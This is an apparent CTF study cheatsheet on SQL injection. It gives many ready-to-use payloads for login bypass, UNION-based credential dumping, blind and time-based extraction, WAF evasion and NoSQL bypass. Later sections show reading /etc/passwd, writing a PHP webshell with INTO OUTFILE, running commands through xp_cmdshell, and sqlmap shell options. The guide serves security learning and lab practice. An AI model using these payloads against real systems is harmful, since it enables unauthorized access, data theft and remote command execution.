# SQL & SQL Injection Cheatsheet

SQL you'll actually need for CTF web challenges — enough query basics to read what's going on, then the injection techniques. Lab/authorized targets only.

Goes with the **How to Approach a CTF** guide — when a web app has a login, search box, or `?id=1` URL, this is what you reach for.

---

## SQL basics (enough to read a query)

```sql
SELECT username, password FROM users WHERE id = 1;
SELECT * FROM users WHERE name = 'admin';
SELECT * FROM products WHERE price < 50 ORDER BY price;
SELECT COUNT(*) FROM users;
```

| Piece | Means |
|---|---|
| `SELECT col FROM table` | get these columns from this table |
| `WHERE x = 'y'` | only rows matching |
| `UNION SELECT` | stick a second query's results onto the first |
| `--` or `#` | comment — ignore the rest of the line |
| `'` | string quote — the character that usually breaks things |
| `OR 1=1` | a condition that's always true |

The whole game of injection: your input lands *inside* one of these queries, and you break out of the string to add your own SQL.

---

## Step 1 — spotting injection

Put these into any input (login field, search box, URL `?id=`) and watch for an error, a change in results, or a login that shouldn't work:

```
'
"
')
';
1'
1' -- -
1 OR 1=1
' OR '1'='1
```

- An **SQL error** (syntax error, unclosed quote) = injectable, probably error-based.
- **More results than expected** / different page = injectable.
- **No error but behaves differently** with `AND 1=1` vs `AND 1=2` = blind.

Comment syntax to close off the rest of the query: `-- ` (dash-dash-space), `#` (MySQL), or `/* */`. In URLs the space after `--` often needs to be `--+` or `-- -`.

---

## Step 2 — auth bypass (login forms)

The classic. The app runs something like:
```sql
SELECT * FROM users WHERE user='INPUT' AND pass='INPUT';
```
Feed the **username** field one of these to make the WHERE always true and comment out the password check:

```
admin' --
admin' #
admin'/*
' OR 1=1 --
' OR '1'='1' --
' OR 1=1 LIMIT 1 --
```
If it logs you in, you're in. `admin' --` logs you in *as admin specifically* (comments out the password), which is usually what you want.

---

## Step 3 — UNION-based (pull data onto the page)

Use when results are shown on the page. Three sub-steps:

**A. Find the number of columns** — increase until it stops erroring:
```sql
' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --      (errors at the real count + 1)
```
Or:
```sql
' UNION SELECT NULL --
' UNION SELECT NULL,NULL --
' UNION SELECT NULL,NULL,NULL --   (no error = right column count)
```

**B. Find which column prints on the page** — replace NULLs with markers:
```sql
' UNION SELECT 1,2,3 --     (see which number shows up, e.g. "2")
```

**C. Put data in that column:**
```sql
' UNION SELECT 1,version(),3 --
' UNION SELECT 1,database(),3 --
' UNION SELECT 1,user(),3 --
```

> Column counts must match and types must be compatible — that's why you start with NULLs (NULL fits any type).

---

## Step 4 — enumerate the database

Once UNION works, walk the schema through `information_schema` (MySQL/Postgres/MSSQL):

```sql
-- list databases
' UNION SELECT 1,schema_name,3 FROM information_schema.schemata --

-- list tables in the current DB
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database() --

-- list columns in a table (e.g. users)
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users' --

-- dump the goods
' UNION SELECT 1,concat(username,':',password),3 FROM users --
```
`group_concat(...)` (MySQL) crams many rows into one field when only one row prints:
```sql
' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users --
```
(`0x3a` = a colon, handy when quotes are filtered.)

---

## Step 5 — error-based (data leaks in the error message)

When the page shows SQL errors but not query results (MySQL):
```sql
' AND extractvalue(1,concat(0x7e,(SELECT version()))) --
' AND updatexml(1,concat(0x7e,(SELECT database())),1) --
```
The data comes back *inside* the error text after the `~` (0x7e).

---

## Step 6 — blind injection (no output, no errors)

The page only reacts true/false, or not at all. Slow but reliable.

**Boolean-based** — compare true vs false responses:
```sql
' AND 1=1 --      (page normal = true)
' AND 1=2 --      (page different/empty = false)
-- then ask yes/no questions, char by char:
' AND substring((SELECT database()),1,1)='a' --
' AND (SELECT COUNT(*) FROM users)>5 --
```

**Time-based** — when there's no visible difference at all, make it *wait*:
```sql
-- MySQL
' AND IF(1=1,SLEEP(5),0) --
' AND IF(substring(database(),1,1)='a',SLEEP(5),0) --
-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END --
-- MSSQL
'; IF (1=1) WAITFOR DELAY '0:0:5' --
```
If the response takes 5s, the condition was true. You brute each character this way (automate it — see sqlmap).

---

## DBMS syntax differences (the part that trips people up)

| Thing | MySQL | PostgreSQL | MSSQL | SQLite |
|---|---|---|---|---|
| Version | `version()` | `version()` | `@@version` | `sqlite_version()` |
| Current DB | `database()` | `current_database()` | `db_name()` | — |
| Current user | `user()` | `current_user` | `system_user` | — |
| Comment | `-- ` / `#` | `--` | `--` | `--` |
| String concat | `concat(a,b)` | `a\|\|b` | `a+b` | `a\|\|b` |
| List tables | `information_schema.tables` | `information_schema.tables` | `information_schema.tables` | `sqlite_master` |
| Sleep | `SLEEP(5)` | `pg_sleep(5)` | `WAITFOR DELAY '0:0:5'` | — |

Figure out the DBMS first (version string, error wording, which comment works), *then* use the right column.

---

## Step 7 — files & RCE (when the stars align)

```sql
-- MySQL: read a file (needs FILE privilege)
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3 --
-- MySQL: write a webshell (needs FILE priv + writable webroot)
' UNION SELECT 1,'<?php system($_GET["c"]); ?>',3 INTO OUTFILE '/var/www/html/sh.php' --
-- MSSQL: command execution (if xp_cmdshell is enabled)
'; EXEC xp_cmdshell 'whoami' --
```
These are the jump from "I can read the DB" to "I have a shell." Often gated by privileges — try them, don't count on them.

---

## sqlmap (automate the boring part)

Great once you've *confirmed* injection manually (and for blind, where hand-brute is painful). Loud — CTF/lab only.

```bash
sqlmap -u "http://site/page?id=1" --batch
sqlmap -u "http://site/page?id=1" --dbs                 # list databases
sqlmap -u "http://site/page?id=1" -D shop --tables      # tables in 'shop'
sqlmap -u "http://site/page?id=1" -D shop -T users --dump   # dump a table
sqlmap -r request.txt --batch                           # use a saved Burp request (POST/headers/cookies)
sqlmap -u "..." --os-shell                              # try for a shell
```

| Flag | Does |
|---|---|
| `--batch` | take defaults, don't ask |
| `-r file` | replay a saved raw HTTP request (best for POST/auth) |
| `--dbs` / `--tables` / `--columns` / `--dump` | enumerate at each level |
| `-D` / `-T` / `-C` | pick database / table / column |
| `--level` / `--risk` | 1–5 / 1–3, crank when default finds nothing |
| `--technique=T` | force a type (B=boolean, T=time, U=union, E=error) |
| `--tamper=space2comment` | WAF-evasion scripts |
| `--os-shell` / `--sql-shell` | interactive shells |

---

## Filters & WAF basics

If quotes/keywords are blocked, try:
- **Case/space tricks:** `UnIoN SeLeCt`, `UNION/**/SELECT`, tabs/newlines for spaces.
- **No quotes:** use hex — `0x61646d696e` instead of `'admin'`; `char(97,...)`.
- **Encoding:** URL-encode (`%27` = `'`), double-encode, or Unicode.
- **Alternate comments:** `-- `, `#`, `/**/`.
- sqlmap's `--tamper` scripts do these automatically.

---

## NoSQL (MongoDB) — when it's not SQL at all

Some apps use MongoDB. Auth bypass looks different:
```
# in JSON body:
{"user":{"$ne":null},"pass":{"$ne":null}}
{"user":"admin","pass":{"$gt":""}}
# in URL params:
user[$ne]=x&pass[$ne]=x
```
If classic `' OR 1=1` does nothing but the app feels injectable, try NoSQL operators.

---

## Practice
- **PortSwigger Web Security Academy** (free) — the SQLi labs are the gold standard; do all of them.
- **TryHackMe** — "SQL Injection" and "SQLMAP" rooms.
- Set up **DVWA** or **bWAPP** locally to practice safely.

*Authorized targets only — SQLi against a system you don't own is a crime, not a CTF.*
